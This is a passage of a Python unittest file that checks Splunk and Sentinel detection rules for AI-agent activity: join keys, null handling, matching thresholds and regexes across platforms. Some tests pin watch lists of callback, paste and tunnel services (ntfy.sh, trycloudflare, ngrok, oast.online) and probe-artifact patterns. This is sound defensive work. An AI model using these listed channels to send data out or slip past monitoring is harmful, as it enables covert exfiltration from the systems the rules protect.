        self.assertEqual(pair.group("parent"), r"c:\program files\tomcat\bin\tomcat10.exe")
        for name in self.PARENTS + self.BY_PREFIX:
            for path in (name, "/usr/sbin/" + name, "c:\\srv\\bin\\" + name):
                self.assertRegex(path, rx, path)
        for name in self.NOT_WEB:
            self.assertNotRegex("/usr/bin/" + name, rx, name)


class MorpheusPortTests(unittest.TestCase):
    """REGRESSION. R-C-AGT-003-M ports Morpheus R-C-002 (TA-morpheus-lineage savedsearches.conf) and
    had dropped three of its conditions without saying so: the settled host, ja4_client_observations
    of 20 or more, without which novelty fires on every host the estate has only just started seeing;
    the community_id join that takes the pair from the flow record; and the 120 second tolerance
    between the two sensors' clocks. What it changes on purpose is named in its description."""

    def test_r_c_agt_003_m_keeps_r_c_002_s_settled_host_join_and_tolerance(self):
        keys = dict(conf_stanzas(read_asset("splunk-morpheus-native.conf")))[
            "R-C-AGT-003-M - New TLS client then regular calls to an LLM API"]
        search, description = keys["search"], keys["description"]
        self.assertIn("ja4_client_observations>=20", search)
        self.assertIn("| join type=left max=1 tenant_id community_id [search", search)
        self.assertIn("src_ip = coalesce(carried_src, src_ip), dst_ip = coalesce(carried_dst, dst_ip)", search)
        self.assertIn("| where t_flow >= t_tls - 120 AND t_flow <= t_tls + 3600", search)
        self.assertNotIn("flow_size_cv", search)
        for change in ("no flow_size_cv condition", "under 0.3 rather than 0.15"):
            self.assertIn(change, description)

    @staticmethod
    def _connection_join_problems(search):
        """What is wrong with how a search over Morpheus's score events joins its records."""
        flat = re.sub(r"\\\n", " ", search)
        problems = []
        for by in re.findall(r"\| join ((?:\w+=\S+ )*)([^\[|]*)\[", flat):
            if "tenant_id" not in by[1].split():
                problems.append(f"joins on {by[1].strip()} without tenant_id")
        for inner in re.findall(r"\[search ([^\]]*)\]", flat):
            if re.search(r"\b(?:first|last|earliest|latest)\((?:src|dst)_ip\)", inner):
                if "flow_role=initiator" not in inner.split("|")[0].split():
                    problems.append("takes a connection's ends from any of its records")
            for by in re.findall(r"\| stats [^|]* BY ([^|]*)", inner):
                if "tenant_id" not in by.split():
                    problems.append(f"groups by {by.strip()} inside a join without tenant_id")
        # Every field list on the way to a join has to carry its keys, or the join compares nulls.
        for fields in re.findall(r"\| fields ([^|\]]*)", flat):
            if "tenant_id" not in fields.split():
                problems.append(f"drops tenant_id with fields {fields.strip()}")
        last = re.findall(r"\| stats [^|]* BY ([^|]*)", flat)[-1]
        if "| join " in flat and "tenant_id" not in last.split():
            problems.append(f"reports by {last.strip()} without tenant_id")
        return problems

    def test_a_joined_rule_reads_the_openers_record_within_one_tenant(self):
        """REGRESSION. A flow exporter may write two records for one connection, and the one for the
        reply names the server as its source. R-C-AGT-003-M took the pair from whichever it met first,
        so a reply met first sent the join looking for calls from the API to the host, and the rule
        missed the match. It also joined on addresses alone, and two tenants may use the same private
        ones. Morpheus fixed both in R-C-002 (kj299/Morpheus#188), the rule this one ports."""
        joined = 0
        for name, keys in conf_stanzas(read_asset("splunk-morpheus-native.conf")):
            search = keys.get("search", "")
            if "| join " not in search:
                continue
            joined += 1
            self.assertEqual(self._connection_join_problems(search), [], name)
        self.assertEqual(joined, 1, "R-C-AGT-003-M is the one rule here that joins two layers' records")

    def test_r_c_agt_003_m_wants_calls_that_start_after_the_new_client(self):
        """REGRESSION. The rule took any regular call in the hour after a new TLS client, so a library update
        under an agent that had been calling its API all day fired it. R-C-002 takes the first regular record
        of the pair, and so does this rule now. The first record is only the first if something before the
        handshake was read: with the calls read over the handshakes' own two hours, one at the start of them
        has nothing behind it, and the running calls look new. An hour further back is not enough either: a library
        update shows on one of the job's own calls, so the call before it is a whole period back. Two hours is the
        longest period there is, since Morpheus calls nothing regular without twelve intervals in a day."""
        keys = dict(conf_stanzas(read_asset("splunk-morpheus-native.conf")))[
            "R-C-AGT-003-M - New TLS client then regular calls to an LLM API"]
        search = re.sub(r"\\\n", " ", keys["search"])
        calls = [inner for inner in re.findall(r"\[search ([^\]]*)\]", search) if "flow_interval_cv<" in inner]
        self.assertEqual(len(calls), 1)
        self.assertRegex(calls[0], r"\| stats [^|]*\bmin\(_time\) AS t_flow\b[^|]* BY tenant_id src_ip dst_ip\s*$")
        minutes = SavedSearchScheduleTests._minutes
        bounds = {name: re.search(r"(?<![.\w])%s=(\S+)" % name, calls[0]) for name in ("earliest", "latest")}
        self.assertTrue(all(bounds.values()), "the calls are read over the handshakes' own window")
        self.assertGreaterEqual(
            minutes(bounds["earliest"].group(1)) - minutes(keys["dispatch.earliest_time"]), 24 * 60 // 12)
        self.assertEqual(bounds["latest"].group(1), keys["dispatch.latest_time"])
        # The handshakes keep the stanza's window: a bound typed into the main search would override it.
        self.assertNotRegex(search[:search.index("[")], r"\bearliest=")

    def test_the_native_file_names_the_fields_an_older_morpheus_lacks(self):
        """dst_port and flow_role joined the layer 3 contract with kj299/Morpheus#188. The file says what each
        rule does without them, and its field check looks for every one of them."""
        text = read_asset("splunk-morpheus-native.conf")
        note = text[text.index("# Field check before enabling."):]
        for field in ("dst_port", "flow_role"):
            self.assertIn(field, text[:text.index("# Field check before enabling.")], field)
            self.assertRegex(note, r"search field IN \([^)]*\b%s\b" % field)

    def test_every_morpheus_rule_writes_what_chain_assembly_reads(self):
        """REGRESSION. The file said the TA's chain assembly search picks these rules up, and three
        of the four wrote no lineage_id, the field that search groups by; R-C-AGT-003-M wrote no
        osi_layer either. The fields are the ones Morpheus's own contract test asks of a risk record
        (test_every_detection_writes_what_chain_assembly_reads_from_its_record)."""
        rules = [(name, keys["search"]) for name, keys in conf_stanzas(read_asset("splunk-morpheus-native.conf"))
                 if "search" in keys]
        self.assertEqual(len(rules), 4)
        for name, search in rules:
            self.assertTrue(search.rstrip().endswith("| collect index=behavior_risk"), name)
            for field in ("rule_id", "risk_score", "osi_layer", "entity_key"):
                self.assertRegex(search, r"\| eval [^|]*\b%s = " % field, (name, field))
            self.assertRegex(search, r"AS lineage_id\b|\blineage_id = mvappend\(", name)
            self.assertRegex(search, r"AS _time\b", name)

    def test_r_d_agt_001_m_counts_a_client_with_no_user_agent(self):
        """REGRESSION. Morpheus writes no http_ua_family for an empty User-Agent header
        (utils/user_agent.py returns None), and a null field makes NOT ... IN (...) null inside
        where, so the rule dropped the very clients R-D-AGT-001 files under "none" and counts."""
        search = dict(conf_stanzas(read_asset("splunk-morpheus-native.conf")))[
            "R-D-AGT-001-M - Agent-shaped enumeration"]["search"]
        fill, test = search.find('| fillnull value="none" http_ua_family'), search.find("NOT http_ua_family IN")
        self.assertTrue(0 <= fill < test, "http_ua_family is tested before it is filled")


class RuleThresholdTests(unittest.TestCase):
    """The Splunk saved searches and the Sentinel rules of the same number are one rule written
    twice, and R-D-AGT-017 to R-D-AGT-020 gained their Sentinel half in the second retrospective.
    The hunts had a threshold comparison; the rules had none. A difference meant by the platform is
    named here with its reason and pinned exactly, so changing a listed number still fails."""

    ONE_SIDE = {
        "R-D-AGT-001": ("splunk", {("<", "300"), ("<", "500"), (">", "200"), (">=", "200"), (">=", "400")},
                        "KQL binds 200 to floor_paths and tests status with between (400 .. 499) and (200 .. 299)"),
        "R-C-AGT-001": ("kql", {(">", "0.7"), (">", "200")},
                        "Splunk chains R-D-AGT-001's risk events; Sentinel has no risk index and recomputes its test"),
        "R-C-AGT-002": ("kql", {("<=", "3"), (">=", "10")},
                        "Splunk chains R-D-AGT-003's risk events; Sentinel recomputes the spray test"),
        "R-D-AGT-014": ("splunk", {(">", "0")},
                        "Splunk drops unmatched values with mvfilter, then keeps rows with mvcount(evidence) > 0"),
        "R-D-AGT-018": ("kql", {(">", "0")}, "Sentinel sets High on an admin success; Splunk scores it 95"),
        "R-D-AGT-021": ("splunk", {(">=", "3")}, "risk_score tier; a Sentinel rule carries no score"),
        "R-D-AGT-028": ("splunk", {(">=", "2")}, "risk_score tier; a Sentinel rule carries no score"),
    }

    def test_every_threshold_of_a_rule_is_the_same_on_both_platforms(self):
        kql = {uid: body for uid, body in kql_units() if uid.startswith("R-")}
        compared = 0
        for fname, name, keys in splunk_searches():
            m = re.match(DETECTION_ID, name)
            if fname != "splunk-savedsearches.conf" or not m or m.group(0) not in kql:
                continue
            uid = m.group(0)
            compared += 1
            spl, sen = TwinHuntTests._thresholds(keys["search"]), TwinHuntTests._thresholds(kql[uid])
            side, extra, _why = self.ONE_SIDE.get(uid, ("", set(), ""))
            if side == "splunk":
                self.assertEqual(spl - sen, extra, f"{uid}: the platform difference listed here is gone or has changed")
                spl -= extra
            elif side == "kql":
                self.assertEqual(sen - spl, extra, f"{uid}: the platform difference listed here is gone or has changed")
                sen -= extra
            self.assertEqual(spl, sen, uid)
        self.assertGreater(compared, 24)


class StatsByNullTests(unittest.TestCase):
    """In the draft of splunk-hunting.conf (6323e10), H-AGT-032, H-AGT-033 and H-AGT-043 grouped by
    an actor built with coalesce() over optional fields, and H-AGT-044 by a requester and a template
    taken straight from extractions. `stats ... BY` leaves out an event whose BY field is null, so
    the hunt was silent exactly where the record is unusual. The review added "(unknown)" fallbacks
    to those four hunts and to no other search; seven scheduled searches carried the same shape.
    That `stats ... BY f` drops events where f is null is from memory, not checked against
    Splunk's documentation."""

    ALWAYS_PRESENT = {"_time", "host", "source", "sourcetype", "index"}

    # stanza id -> {field: why a null is impossible or intended}. A reviewer's decision, on the page.
    BY_FIELD_ALLOWED = {
        "H-AGT-034": {"sourceIPAddress": "CloudTrail records a source address on every event"},
        "H-AGT-035": {"userIdentity.arn": "the search keeps userIdentity.type=AssumedRole, which always carries an ARN"},
        "H-AGT-100": {"device": "a field each tstats groups on, renamed; this check cannot read a by clause that follows a subsearch",
                      "host": "the same, lower-cased with a leading www. taken off"},
        "R-C-AGT-001": {"target_host": "chain is per target host by design; a risk event without one cannot chain"},
        "R-D-AGT-029": {"path_template": "built from groups of one rex, after a where that keeps only rows the rex matched"},
        "R-D-AGT-001-M": {"src_ip": "Morpheus score events are keyed on it"},
        "R-B-AGT-002-M": {"src_ip": "Morpheus score events are keyed on it", "dst_ip": "same", "flow_pair_key": "same"},
        "R-B-AGT-005-M": {"endpoint_host": "Morpheus score events are keyed on it"},
        "R-C-AGT-003-M": {"src_ip": "Morpheus score events are keyed on it",
                          "tenant_id": "Morpheus's contract requires it on every score event (ENVELOPE_COLUMNS)"},
    }

    @classmethod
    def never_null(cls, expr, safe):
        e = expr.strip()
        if re.fullmatch(r'"(?:\\.|[^"\\])*"', e) or re.fullmatch(r"-?\d+(\.\d+)?", e):
            return True
        if re.fullmatch(r"'?[\w.{}]+'?", e):
            return e.strip("'") in safe
        parts = split_top(e, ".")
        if len(parts) > 1 and all(p.strip() for p in parts):
            return all(cls.never_null(p, safe) for p in parts)          # a . b . c
        m = re.fullmatch(r"(lower|upper|trim|tostring|round|tonumber|mvindex|substr)\((.*)\)", e, re.S)
        if m:
            return cls.never_null(split_top(m.group(2), ",")[0], safe)
        m = re.fullmatch(r"(coalesce|mvappend)\((.*)\)", e, re.S)
        if m:
            # mvappend drops its null arguments, so one non-null argument is enough, as in coalesce.
            return any(cls.never_null(a, safe) for a in split_top(m.group(2), ","))
        m = re.fullmatch(r"if\((.*)\)", e, re.S)
        if m:
            a = split_top(m.group(1), ",")
            return len(a) == 3 and cls.never_null(a[1], safe) and cls.never_null(a[2], safe)
        m = re.fullmatch(r"case\((.*)\)", e, re.S)
        if m:
            a = split_top(m.group(1), ",")
            return len(a) >= 2 and a[-2].strip() in ("true()", "1=1") and all(cls.never_null(x, safe) for x in a[1::2])
        return False

    @classmethod
    def by_field_problems(cls, search):
        """Fields a `stats ... BY` groups on that nothing earlier in the search makes non-null."""
        problems, safe = [], set(cls.ALWAYS_PRESENT)
        flat = re.sub(r"\\\n", " ", search)
        # Fields a tstats groups on exist in every row it returns, in the main search or a subsearch.
        for by in re.findall(r"\btstats\b[^|\]]*?\bby\b([^|\]]*)", flat, re.I):
            for f in re.findall(r"[A-Za-z_][\w.]*", by):
                safe |= {f, f.split(".")[-1]}
        # A literal assigned inside a subsearch (eval kind = "web") survives the union.
        for f in re.findall(r"\[[^\]]*?\beval\s+(\w+)\s*=\s*\"[^\"]*\"\s*\]", flat):
            safe.add(f)
        for cmd in spl_commands(search):
            head = cmd.split(None, 1)[0]
            body = cmd[len(head):]
            if head == "eval":
                for part in split_top(body, ","):
                    m = re.match(r"\s*([A-Za-z_][\w.]*|'[^']+')\s*=(?!=)(.*)$", part, re.S)
                    if m:
                        field = m.group(1).strip("'")
                        (safe.add if cls.never_null(m.group(2), safe) else safe.discard)(field)
            elif head == "fillnull":
                safe |= set(re.findall(r"[A-Za-z_][\w.]*", re.sub(r"value=\S+", "", body)))
            elif head == "where":
                safe |= set(re.findall(r"isnotnull\(\s*'?([\w.]+)'?\s*\)", body))
                safe |= set(re.findall(r"\b([A-Za-z_][\w.]*)\s*(?:>=|<=|>|<|=|!=)\s*(?:\"|\d)", body))
            elif head == "search":
                safe |= set(re.findall(r"\b([A-Za-z_][\w.]*)\s*=\s*\S", body))
            elif head == "rename":
                for a, b in re.findall(r"([\w.*]+)\s+AS\s+([\w.*]+)", body, re.I):
                    if a in safe:
                        safe.add(b)
            elif head == "stats":
                m = re.search(r"\bBY\b(.*)$", unquote(body), re.I | re.S)
                fields = [f.strip("'") for f in re.findall(r"'[^']+'|[A-Za-z_][\w.{}]*", m.group(1))] if m else []
                problems += [f for f in fields if f not in safe]
                safe = set(fields) | set(cls.ALWAYS_PRESENT)
                safe |= set(re.findall(r"\b(?:count|dc|sum)\b(?:\([^)]*\))?\s+AS\s+(\w+)", body, re.I))
            # rex: a capture group is null when the pattern misses, so it makes nothing safe.
        return problems

    def test_a_stats_by_field_is_made_non_null_first_or_is_named_with_a_reason(self):
        failures, allowed_and_seen = [], set()
        for fname, name, keys in splunk_searches():
            m = re.match(DETECTION_ID, name)
            if not m:
                continue                           # baseline builders: a null key is not a lookup row
            allowed = self.BY_FIELD_ALLOWED.get(m.group(0), {})
            for field in self.by_field_problems(keys["search"]):
                if field in allowed:
                    allowed_and_seen.add((m.group(0), field))
                else:
                    failures.append(f"{fname} [{m.group(0)}] stats BY {field}")
        self.assertEqual(failures, [], "\n" + "\n".join(failures))
        listed = {(uid, f) for uid, fields in self.BY_FIELD_ALLOWED.items() for f in fields}
        self.assertEqual(listed - allowed_and_seen, set(), "allowed, but no longer grouped on unchecked: take it off the list")


class MissingValueTests(unittest.TestCase):
    """A Sentinel query leaves out an event with no source, destination or account by testing
    isnotempty(). Its Splunk twin reads a CIM data model, and there the field is not null. By a
    community reading of the CIM app's JSON (github.com/machinedatainsights/splunk-cim-reference,
    the file for CIM 8.8.0, read 2026-12-12; not checked against a Splunk install) the data model
    holds the word "unknown" for it. So no null test and no fillnull_value fires, and every event
    without the value is one source named "unknown": a public address in H-AGT-062, one account
    with every failure in H-AGT-080, one hash for every unhashed file in H-AGT-065, whose test read
    "none". Sixteen searches, found on 2026-12-12 by following one review finding to its cause.
    Each empty test a KQL twin makes is listed with the Splunk tests that answer it, or with the
    reason none is needed. A search whose twin makes no such test is not changed: both sides then
    group such events together, and the two headers say so."""

    # id -> {the value the KQL twin tests for empty: the tests the Splunk search holds for it}
    ANSWERED = {
        "H-AGT-055": {"SourceIp": ('All_Traffic.src!="unknown"',), "Destination": ('All_Traffic.dest!="unknown"',)},
        "H-AGT-062": {"SourceIP": ('All_Traffic.src!="unknown"',)},
        "H-AGT-065": {"SHA256": ('if(file_hash="none" OR file_hash="unknown", "name:" . lower(file_name), file_hash)',)},
        "H-AGT-066": {"SrcIpAddr": ('Web.src!="unknown"',)},
        "H-AGT-069": {"DstIpAddr": ('All_Traffic.dest!="unknown"',)},
        "H-AGT-071": {"SrcIpAddr": ('Web.src!="unknown"',), "Dst": ('Web.dest!="unknown"',)},
        "H-AGT-077": {"SrcIpAddr": ('All_Traffic.src!="unknown"',)},
        "H-AGT-080": {"TargetUsername": ('Authentication.user!="unknown"',)},
        "H-AGT-087": {"HttpUserAgent": ('Web.http_user_agent!="unknown"',), "SrcIpAddr": ('Web.src!="unknown"',)},
        "H-AGT-090": {"SrcIpAddr": ('| where src!="none" AND src!="unknown" AND',)},
        "H-AGT-094": {"SrcIpAddr": ('| where src!="none" AND src!="unknown" \\',)},
        "H-AGT-095": {"SrcIpAddr": ('| where src!="none" AND src!="unknown" \\',)},
        "H-AGT-096": {"SrcIpAddr": ('| where src!="none" AND src!="unknown" \\',)},
        "H-AGT-099": {"SrcIpAddr": ('| where src!="none" AND src!="unknown" \\',)},
        "H-AGT-101": {"DstIpAddr": ('All_Traffic.dest!="unknown"',)},
        "R-D-AGT-001": {"HttpUserAgent": ('http_user_agent="none" OR http_user_agent="unknown", "none"',)},
        "R-B-AGT-002": {"Src": ('from datamodel=Web.Web where Web.src!="unknown" by',
                                'from datamodel=Authentication.Authentication where Authentication.src!="unknown" by')},
        "R-D-AGT-017": {"SrcIpAddr": ('Web.src!="unknown"',)},
        "R-D-AGT-018": {"SrcIpAddr": ('Authentication.src!="unknown"',), "TargetUsername": ('Authentication.user!="unknown"',)},
        "R-D-AGT-019": {"SrcIpAddr": ('Authentication.src!="unknown"',), "TargetUsername": ('Authentication.user!="unknown"',)},
        "R-D-AGT-028": {"SrcIpAddr": ('Authentication.src!="unknown"',), "TargetUsername": ('Authentication.user!="unknown"',)},
    }
    # id -> {the value the KQL twin tests for empty: why the Splunk search holds no test for it}
    NOT_NEEDED = {
        "H-AGT-055": {"LocalIP": "a web server's own address is kept only where cidrmatch finds it in a private range, which the word is not"},
        "H-AGT-057": {"Verb": "cut from the command line by a pattern; not a data-model field"},
        "H-AGT-069": {"Process": "a column the KQL hunt lists; the description says the CIM network model does not carry it"},
        "H-AGT-078": {"Process": "a column the KQL hunt lists, taken from its endpoint leg"},
        "H-AGT-100": {"Process": "a column the KQL hunt lists; the description says neither Splunk data model carries it"},
        "H-AGT-101": {"Process": "a column the KQL hunt lists; the description says the CIM network model does not carry it"},
        "H-AGT-083": {"Marker": "cut from the URL by a pattern; not a data-model field", "Nonce": "the same"},
        "H-AGT-085": {"Remote": "cut from the command line by a pattern; not a data-model field", "RemoteHost": "the same"},
        "R-B-AGT-004": {"RemoteUrl": "a query that reads unknown matches no row of llm_api_domains.csv and goes out there"},
        "R-D-AGT-012": {"Ioc": "the sweep matches listed values only, and the word is not one of them"},
        "R-D-AGT-028": {"EventResultDetails": "tested with isempty, to keep a failure that gives no reason; nothing is left out by it"},
    }
    WORD = r'[\w.]+\s*!?=\s*"unknown"'

    def test_every_empty_test_of_a_kql_twin_is_answered_or_named_with_a_reason(self):
        kql = dict(kql_units())
        compared = set()
        for fname, name, keys in splunk_searches():
            m = re.match(DETECTION_ID, name)
            uid, search = (m.group(0) if m else name), keys["search"]
            words = set(re.findall(self.WORD, search))
            if uid not in kql or not re.search(r"(?<![a-z])tstats\b", search):
                # No twin, or no data model read: nothing here should be testing for the word.
                self.assertEqual(words, set(), f"{fname} [{uid}]")
                continue
            tested = set(re.findall(r"\bis(?:not)?empty\((\w+)\)", kql[uid]))
            answered, excused = self.ANSWERED.get(uid, {}), self.NOT_NEEDED.get(uid, {})
            self.assertEqual(tested, set(answered) | set(excused), uid)
            self.assertEqual(set(answered) & set(excused), set(), uid)
            for value, tests in answered.items():
                for test in tests:
                    self.assertIn(test, search, f"{uid}: {value}")
            # Each header says of the searches it names that the description says so. Two of
            # the sixteen did not: H-AGT-087 and R-D-AGT-001.
            if answered:
                self.assertRegex(keys["description"], r'reads (?:"none" or )?"unknown"', uid)
            # And the other way: a test for the word that answers nothing the twin does.
            listed = {w for tests in answered.values() for t in tests for w in re.findall(self.WORD, t)}
            self.assertEqual(words, listed, uid)
            compared.add(uid)
        self.assertEqual((set(self.ANSWERED) | set(self.NOT_NEEDED)) - compared, set(), "listed, but no longer a data-model twin")

    def test_each_header_names_the_searches_that_leave_the_word_out(self):
        for fname, prefix in (("splunk-hunting.conf", "H-"), ("splunk-savedsearches.conf", "R-")):
            head = read_asset(fname).split("\n[", 1)[0]
            para = re.search(r"^# A value the event did not carry.*?^#$", head, re.S | re.M).group(0)
            self.assertEqual(set(re.findall(DETECTION_ID, para)), {uid for uid in self.ANSWERED if uid.startswith(prefix)}, fname)
            self.assertIn("not checked", para)

    def test_the_header_names_every_hunt_that_reads_an_accelerated_data_model(self):
        # The list is what tells a reader which hunts see only as far back as a summary range.
        # H-AGT-090 was added on 2026-12-12 and left out of it the same day.
        head = read_asset("splunk-hunting.conf").split("\n[", 1)[0]
        para = re.search(r"^# (H-AGT-036 to H-AGT-039.*?whatever the time range says\.)", head, re.S | re.M).group(1)
        para = re.sub(r"\n# ?", " ", para)
        named = set(re.findall(r"H-AGT-\d{3}", para))
        for a, b in re.findall(r"H-AGT-(\d{3}) to H-AGT-(\d{3})", para):
            named |= {"H-AGT-%03d" % n for n in range(int(a), int(b) + 1)}
        spl = {re.match(DETECTION_ID, name).group(0): keys["search"]
               for fname, name, keys in splunk_searches() if fname == "splunk-hunting.conf"}
        reading = {uid for uid, s in spl.items() if re.search(r"(?<![a-z])tstats\b", s)}
        self.assertEqual(named, reading)
        for uid in reading:
            self.assertEqual(len(re.findall(r"(?<![a-z])tstats\b", spl[uid])), spl[uid].count("tstats summariesonly=true"), uid)


class FileEventActionTests(unittest.TestCase):
    """Three detections titled as a file being WRITTEN read file events of every kind, deletions
    included: R-D-AGT-026 and H-AGT-031 (found by review in pull request 72) and H-AGT-039 (found by
    review in pull request 73), then H-AGT-013 and R-D-AGT-013 on 2026-11-28. Same defect, three
    reviews, no test in between."""

    # A detection that only asks whether a file or a hash was ever seen may read every action.
    ANY_FILE_ACTION = {
        "H-AGT-019": "task artifact paths: presence in any event is the signal",
        "R-D-AGT-006": "side-load artifact names: presence is the signal",
        "R-D-AGT-012": "hash sweep: a listed hash in any file event is a match",
        "R-D-AGT-014": "framework artifacts on a host: presence is the signal",
    }

    def test_a_read_of_file_events_tests_the_action_or_is_named_with_a_reason(self):
        untested = set()
        for uid, body in kql_units():
            for m in re.finditer(r"\bDeviceFileEvents\b(.*?)(?=^\s*\(?[A-Z][A-Za-z]+\s*(?:\||$)|\Z)", body, re.S | re.M):
                if "ActionType" not in m.group(1):
                    untested.add(uid)
        for fname, name, keys in splunk_searches():
            for read_ in re.findall(r"datamodel=Endpoint\.Filesystem\b[^\]|]*", keys["search"]):
                if "Filesystem.action" not in read_:
                    untested.add(re.match(DETECTION_ID, name).group(0) if re.match(DETECTION_ID, name) else f"{fname} [{name[:30]}]")
        self.assertEqual(sorted(untested - set(self.ANY_FILE_ACTION)), [], "file events read with no action test")
        self.assertEqual(sorted(set(self.ANY_FILE_ACTION) - untested), [], "now tests the action: take it off the list")

    def test_a_rename_the_splunk_side_does_not_read_is_said_in_its_description(self):
        # The KQL side reads FileRenamed. The CIM Filesystem model has no rename among the values
        # of its action (acl_modified, created, deleted, modified, read, in the CIM 8.8.0 reference
        # MissingValueTests names), and Sysmon logs event 11 "when a file is created or
        # overwritten" (Microsoft's Sysmon page, read 2026-12-12). H-AGT-039 said so; five hunts
        # written after it and the two Sysmon searches did not, against the header's promise that
        # a difference Splunk forces is in the description.
        kql = dict(kql_units())
        checked = set()
        for _fname, name, keys in splunk_searches():
            m = re.match(DETECTION_ID, name)
            if not m or "FileRenamed" not in kql.get(m.group(0), ""):
                continue
            if 'Filesystem.action IN ("created","modified")' in keys["search"]:
                self.assertIn("The CIM Filesystem model has no rename action", keys["description"], m.group(0))
            else:
                self.assertIn("EventCode=11", keys["search"], m.group(0))
                self.assertIn('"when a file is created or overwritten"', keys["description"], m.group(0))
                self.assertIn("reads as FileRenamed, may not be seen here", keys["description"], m.group(0))
            checked.add(m.group(0))
        self.assertEqual(checked, {"H-AGT-039", "H-AGT-040", "H-AGT-056", "H-AGT-065", "H-AGT-070", "H-AGT-084", "H-AGT-089",
                                   "H-AGT-091", "H-AGT-098", "R-D-AGT-013"})


class CallbackServiceListTests(unittest.TestCase):
    """R-D-AGT-016 is one rule written for both platforms, and its list of callback, paste and
    notification services grows by hand on both at once (ntfy.sh was added on 2026-12-04, after
    Microsoft 2026-12-01). A service added to one side only is caught here."""

    def test_both_platforms_watch_the_same_services(self):
        spl = re.search(r"^\[R-D-AGT-016 .*?(?=^\[|\Z)", read_asset("splunk-savedsearches.conf"), re.S | re.M).group(0)
        kql = re.search(r"^name: R-D-AGT-016 .*?(?=^---$|\Z)", read_asset("sentinel-rules.yaml"), re.S | re.M).group(0)
        spl_names = {v[2:] if v.startswith("*.") else v for v in re.findall(r'DNS\.query="([^"]+)"', spl)}
        kql_names = set(re.findall(r'RemoteUrl has "([^"]+)"', kql))
        self.assertGreater(len(kql_names), 6)
        self.assertIn("ntfy.sh", kql_names)
        self.assertEqual(spl_names, kql_names)

    def test_every_tunnel_service_a_hunt_names_is_on_the_rules_list(self):
        """REGRESSION: H-AGT-097 and H-AGT-099 named loca.lt, lhr.life and pinggy.net from
        2026-12-23, and this rule, the only scheduled one that reads such services, did not."""
        kql = re.search(r"^name: R-D-AGT-016 .*?(?=^---$|\Z)", read_asset("sentinel-rules.yaml"), re.S | re.M).group(0)
        watched = set(re.findall(r'RemoteUrl has "([^"]+)"', kql))
        lists = [set(m.replace("\\.", ".").split("|"))
                 for name in ("hunting.kql", "splunk-hunting.conf")
                 for m in re.findall(r"\(((?:[a-z]+\\\.[a-z]+\|)*trycloudflare\\\.com(?:\|[a-z]+\\\.[a-z]+)*)\)",
                                     read_asset(name))]
        self.assertGreaterEqual(len(lists), 6)
        named = set().union(*lists)
        self.assertIn("pinggy.net", named)
        # surge.sh is a static site host and not a tunnel: a server that reaches one is reading a page.
        self.assertEqual(named - watched, {"surge.sh"})
        self.assertIn("ngrok-free.app", watched)

    def test_every_service_the_indicator_file_sends_to_this_rule_is_on_its_list(self):
        # A domain row whose action is "alert from servers only" names a legitimate service that
        # is kept out of the indicator sweep and out of every block list; R-D-AGT-016 is the only
        # rule that reads it. oast.online (Arctic Wolf 2026-12-02) was added to the file and to
        # the rule in one change; a row added without the rule would be read by nothing.
        kql = re.search(r"^name: R-D-AGT-016 .*?(?=^---$|\Z)", read_asset("sentinel-rules.yaml"), re.S | re.M).group(0)
        watched = set(re.findall(r'RemoteUrl has "([^"]+)"', kql))
        with open(IOCS, newline="") as fh:
            sent = {r["value"] for r in csv.DictReader(fh)
                    if r["type"] == "domain" and r["action"].startswith("alert from servers only")}
        self.assertGreaterEqual(len(sent), 4)
        self.assertIn("oast.online", sent)
        self.assertEqual(sent - watched, set())


class TwinRegexTests(unittest.TestCase):
    """A detection written once per platform carried two versions of one expression. In the draft
    of splunk-hunting.conf, H-AGT-044's template pattern was [^\\s]+ in Splunk and [^\\s<&]+ in KQL,
    and H-AGT-032's label pattern stopped after one character in KQL. Then H-AGT-032's counter was
    taken with a left boundary and (?i) in Splunk and with neither in KQL, and R-D-AGT-020 and
    H-AGT-022 drifted the same way for four days. Expressions are compared where both platforms
    carry a regular expression; a difference both sides show fails."""

    REGEX_META = re.compile(r"\\[dsw]|\[\^|\(\?|\{\d")

    # id -> why the two platforms' expressions are meant to differ.
    REGEX_DIFFERS = {
        "R-D-AGT-001": "Splunk needs a full-string replace() pattern; KQL extract() takes the group alone",
        "R-D-AGT-013": "the Splunk rule has a query-log leg KQL does not; the file test is a wildcard list in Splunk",
        "H-AGT-038": "Splunk counts -prune inside the same rex; KQL counts it with a second countof()",
        "H-AGT-040": "Splunk splits the folder off the path with rex; KQL tests the extension by regex",
    }
    # id -> {Splunk expression, normalised: (the KQL expression it stands for, or None for one with no
    # KQL counterpart, and why)}.
    SPLUNK_FORM = {
        "H-AGT-032": {
            "(^|[^a-z0-9])((pentest|artex|artx|art18|csai)-[a-z0-9][a-z0-9_-]*|i\\d{2,7}[-_]?(probe|canary)|(probe|canary)[-_]?i\\d{2,7}|tasks/[^/\\s\"]+/i\\d{2,7}|exp\\d+-worker-i\\d{2,7})":
                ("(^|[^a-z0-9])((pentest|artex|artx|art18|csai)-[a-z0-9][a-z0-9_-]*|i\\d{2,7}[-_]?(probe|canary)|(probe|canary)[-_]?i\\d{2,7}|tasks/[^/\\s]+/i\\d{2,7}|exp\\d+-worker-i\\d{2,7})",
                 "_raw is JSON in Splunk, so a double quote also ends the tasks/ segment"),
            "^[^a-za-z0-9]+": ("[^a-za-z0-9]+", "replace() needs the anchor that KQL's trim_start() implies"),
            'identity/claims/upn"\\s*:\\s*"([^"]+)"': (None, "Splunk reads the claim from raw JSON; KQL has it as a column"),
            'identity/claims/objectidentifier"\\s*:\\s*"([^"]+)"': (None, "same"),
        },
        "R-D-AGT-027": {
            "artexprobe|^(i[0-9]{2,7}[-_]?(probe|canary)|pentest[-_]?prob)":
                ("^(i[0-9]{2,7}[-_]?(probe|canary)|pentest[-_]?prob)",
                 "Splunk folds the artexprobe substring into the match(); KQL tests it with contains"),
        },
    }

    @staticmethod
    def normal(rx, splunk):
        if splunk:
            rx = rx.replace('\\"', '"').replace("\\\\", "\\")
        rx = re.sub(r"\(\?<\w+>", "(", rx).replace("(?:", "(")
        rx = re.sub(r"^\(\?i\)", "", rx).replace("\\z", "$")
        return rx.lower()

    # KQL writes a string four ways: @'...' and @"..." take no escapes and double their own quote,
    # '...' and "..." take backslash escapes. Read with the double-quoted forms only, as this test
    # first did, a regular expression written @'...' because it holds a double quote (H-AGT-079)
    # was read as fragments running from one literal into the next.
    KQL_STRING = re.compile(r"@'((?:[^']|'')*)'" r'|@"((?:[^"]|"")*)"' r"|'((?:[^'\\]|\\.)*)'" r'|"((?:[^"\\]|\\.)*)"')

    def strings(self, text, splunk):
        if splunk:
            return re.findall(r'"((?:[^"\\]|\\.)*)"', text)
        out = []
        for m in self.KQL_STRING.finditer(text):
            if m.group(1) is not None:
